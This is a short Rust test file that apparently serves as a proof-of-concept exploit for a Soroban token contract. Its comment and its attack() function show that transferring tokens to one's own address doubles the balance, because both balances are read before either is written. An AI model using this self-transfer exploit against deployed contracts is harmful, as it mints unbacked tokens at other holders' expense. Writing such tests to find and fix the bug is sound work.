// Both balances are read before either is written, so a transfer to yourself creates tokens.

use super::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let user = Address::generate(&env);
    let client = TokenClient::new(&env, &env.register(Token, (user.clone(), 100i128)));
    env.mock_all_auths();
    client.transfer(&user, &Address::generate(&env), &10);
    assert_eq!(client.balance(&user), 90);

    let _ = client.try_transfer(&user, &user, &90);
    client.balance(&user) == 180
}
